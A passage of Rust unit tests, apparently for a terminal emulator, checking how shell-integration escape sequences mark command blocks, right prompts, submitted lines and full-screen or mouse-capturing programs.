        h.feed("\x1b]133;A\x07% \x1b]133;B\x07\x1b[30G~/projects\x1b[3G");
        h.feed(command);
    }

    fn typed_of_first(h: &mut Harness) -> Typed {
        let id = h.blocks.iter().next().unwrap().id;
        h.blocks.typed(&h.term, id).expect("a block")
    }

    #[test]
    fn the_running_command_and_its_start_for_the_job_overview() {
        let mut h = Harness::new(6, 40, 100);
        assert_eq!(h.blocks.running(), None);
        h.feed("\x1b]133;A\x07$ \x1b]133;B\x07make test\r\n");
        assert_eq!(h.blocks.running(), None, "not started yet");
        let started = h.clock;
        h.feed("\x1b]133;C\x07");
        h.tick(5000);
        assert_eq!(h.blocks.running(), Some((started, "make test".to_owned())));
        h.feed("ok\r\n\x1b]133;D;0\x07");
        assert_eq!(h.blocks.running(), None, "ended");
        // A guessed block: the line submitted for it while its command is not read yet.
        h.feed("\r\n");
        h.feed("me@box:~$ ");
        h.estimate(Estimate::Prompt);
        h.blocks.note_submitted(Some("sleep 600"));
        h.feed("sleep 600");
        let started = h.clock;
        h.estimate(Estimate::Command);
        h.tick(1000);
        assert_eq!(h.blocks.running(), Some((started, "sleep 600".to_owned())));
    }

    #[test]
    fn the_running_command_is_known_while_it_runs_only() {
        let mut h = Harness::new(6, 40, 100);
        assert_eq!(h.blocks.running_typed(), None);
        h.feed("\x1b]133;A\x07$ \x1b]133;B\x07make test");
        assert_eq!(h.blocks.running_typed(), None);
        h.feed("\r\n\x1b]133;C\x07");
        assert_eq!(
            h.blocks.running_typed().map(|typed| typed.text),
            Some("make test".to_owned())
        );
        h.feed("ok\r\n\x1b]133;D;0\x07");
        assert_eq!(h.blocks.running_typed(), None);
    }

    #[test]
    fn a_right_prompt_is_no_part_of_the_command() {
        // The line buffer knows what was submitted: it ends the command, for sure.
        let mut h = Harness::new(6, 40, 100);
        with_right_prompt(&mut h, "rm -rf build");
        h.blocks.note_submitted(Some("rm -rf build"));
        h.feed("\r\n\x1b]133;C\x07\x1b]133;D;0\x07");
        assert_eq!(
            typed_of_first(&mut h),
            Typed {
                text: "rm -rf build".into(),
                certain: true
            }
        );
        assert_eq!(h.blocks.take_finished()[0].command, "rm -rf build");
        // Without it (history recall, completion): a right prompt is guessed and cut off, but
        // the command is not certain (Run again refuses it).
        let mut h = Harness::new(6, 40, 100);
        with_right_prompt(&mut h, "rm -rf build");
        h.feed("\r\n\x1b]133;C\x07\x1b]133;D;0\x07");
        assert_eq!(
            typed_of_first(&mut h),
            Typed {
                text: "rm -rf build".into(),
                certain: false
            }
        );
        // A submitted line the grid does not show (the shell expanded an abbreviation): the
        // grid counts.
        let mut h = Harness::new(6, 40, 100);
        with_right_prompt(&mut h, "git checkout");
        h.blocks.note_submitted(Some("gco"));
        h.feed("\r\n\x1b]133;C\x07");
        assert_eq!(
            typed_of_first(&mut h),
            Typed {
                text: "git checkout".into(),
                certain: false
            }
        );
        // The right prompt at the very last column (`ZLE_RPROMPT_INDENT=0`) too.
        let mut h = Harness::new(6, 40, 100);
        h.feed("\x1b]133;A\x07% \x1b]133;B\x07\x1b[36G12:00\x1b[3Gls");
        h.feed("\r\n\x1b]133;C\x07");
        assert_eq!(typed_of_first(&mut h).text, "ls");
    }

    #[test]
    fn without_a_right_prompt_the_whole_line_is_the_command() {
        for (line, wanted) in [
            // Blanks inside a command that does not reach the edge stay.
            ("echo a    b", "echo a    b"),
            // A single long word up to the edge is the command, not a right prompt.
            (
                "echo 0123456789012345678901234567890xy",
                "echo 0123456789012345678901234567890xy",
            ),
        ] {
            let mut h = Harness::new(6, 40, 100);
            h.feed(&format!(
                "\x1b]133;A\x07$ \x1b]133;B\x07{line}\r\n\x1b]133;C\x07"
            ));
            assert_eq!(
                typed_of_first(&mut h),
                Typed {
                    text: wanted.into(),
                    certain: true
                },
                "{line}"
            );
        }
        // A command that wraps onto the next row: no right prompt is guessed on it.
        let mut h = Harness::new(6, 20, 100);
        h.feed("\x1b]133;A\x07$ \x1b]133;B\x07echo aa  bb cc dd ee ff\r\n\x1b]133;C\x07");
        assert_eq!(
            typed_of_first(&mut h),
            Typed {
                text: "echo aa  bb cc dd ee ff".into(),
                certain: true
            }
        );
        // The submitted line matches the grid: also certain, the same text.
        let mut h = Harness::new(6, 40, 100);
        h.prompt();
        h.blocks.note_submitted(Some("ls -l "));
        h.feed("ls -l\r\n\x1b]133;C\x07");
        assert_eq!(
            typed_of_first(&mut h),
            Typed {
                text: "ls -l".into(),
                certain: true
            }
        );
    }

    #[test]
    fn a_submitted_line_only_counts_for_the_prompt_it_was_typed_at() {
        let mut h = Harness::new(6, 40, 100);
        // Typed while a command runs (an answer to its question): no hint for anything.
        start(&mut h, "make");
        h.blocks.note_submitted(Some("y"));
        h.feed("\x1b]133;D;0\x07");
        // A prompt that came after it forgets it too.
        h.prompt();
        h.blocks.note_submitted(Some("ls"));
        h.feed("\r\n");
        with_right_prompt(&mut h, "ls");
        h.feed("\r\n\x1b]133;C\x07");
        let newest = h.blocks.iter().last().unwrap().id;
        assert!(!h.blocks.typed(&h.term, newest).unwrap().certain);
    }

    #[test]
    fn no_block_text_over_a_full_screen_program() {
        let mut h = Harness::new(6, 40, 100);
        h.run("ls", "a\r\nb\r\n", 0, 10);
        h.prompt();
        let id = h.blocks.iter().next().unwrap().id;
        h.feed("\x1b[?1049h");
        assert_eq!(h.blocks.command_text(&h.term, id), None);
        assert_eq!(h.blocks.typed(&h.term, id), None);
        assert_eq!(h.blocks.output_text(&h.term, id, MAX_TEXT_BYTES), None);
        assert!(!h.blocks.select_output(&mut h.term, id));
        assert!(h.term.selection.is_none());
        h.feed("\x1b[?1049l");
        assert_eq!(h.blocks.command_text(&h.term, id).as_deref(), Some("ls"));
        assert!(h.blocks.select_output(&mut h.term, id));
    }

    #[test]
    fn no_header_while_a_program_has_the_mouse() {
        let mut h = Harness::new(6, 40, 100);
        h.run("ls", "a\r\n", 0, 10);
        let id = h.blocks.iter().next().unwrap().id;
        assert!(h.blocks.header_info(&h.term, id).is_some());
        h.feed("\x1b[?1000h");
        assert!(program_has_mouse(&h.term));
        assert!(h.blocks.header_info(&h.term, id).is_none());
        h.feed("\x1b[?1000l");
        assert!(h.blocks.header_info(&h.term, id).is_some());
    }
}
